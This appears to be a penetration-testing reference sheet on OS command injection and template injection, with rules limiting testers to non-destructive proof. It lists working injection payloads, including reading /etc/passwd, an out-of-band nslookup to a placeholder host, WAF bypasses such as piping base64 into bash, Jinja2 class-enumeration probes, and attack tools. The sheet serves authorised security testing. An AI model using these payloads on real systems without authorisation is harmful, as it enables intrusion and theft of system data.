# command-injection — Reference: payloads, SSTI, tools, bypasses

Load on demand. CWE-78 (OS command injection), CWE-1336 (SSTI).

## Detection payloads (time-based first, non-destructive)

```
; sleep 5            | sleep 5            $(sleep 5)          `sleep 5`
%0asleep 5           (newline instead of ;)
; ping -c 3 127.0.0.1        (OOB via collaborator: ; nslookup x.oob.example)
```

## Proof payloads (read-only)

```
; id            ; whoami          ; uname -a        ; cat /etc/passwd (first lines)
```

## WAF bypasses

- Newline `%0a` instead of `;` or `|`
- Double URL-encoding
- base64 chain: `echo <b64> | base64 -d | bash` → variant without pipe: `bash<<<$(base64 -d <<< <b64>)`
- `$IFS` instead of spaces
- Comment truncation: `; id #`

## SSTI probes (detect per engine)

```
${7*7}    {{7*7}}    <%= 7*7 %>    {7*7}    #{7*7}
```
49 in response → SSTI. Engine-specific escalation (read-only): Jinja2 `{{config}}`, `{{''.__class__.__mro__[1].__subclasses__()}}` (careful, read-only); Twig, Freemarker, Velocity payloads from PayloadsAllTheThings.

## Tools

| Tool | Role |
|---|---|
| Burp Collaborator / interactsh | OOB detection + exfil channel |
| ffuf | payload fuzzing per param (low rate) |
| commix | command-injection automation (manual confirm first) — github.com/commixproject/commix |
| PayloadsAllTheThings | command injection + SSTI wordlists |

## Rules

- Non-destructive proof only: `id`/`whoami`/file read. No webshells, no reverse shells, no data destruction (safe harbor).
- Time probes: ≤10s, few attempts, off-peak.

## Best-in-field reading

See `../../RESOURCES.md` (injection section).
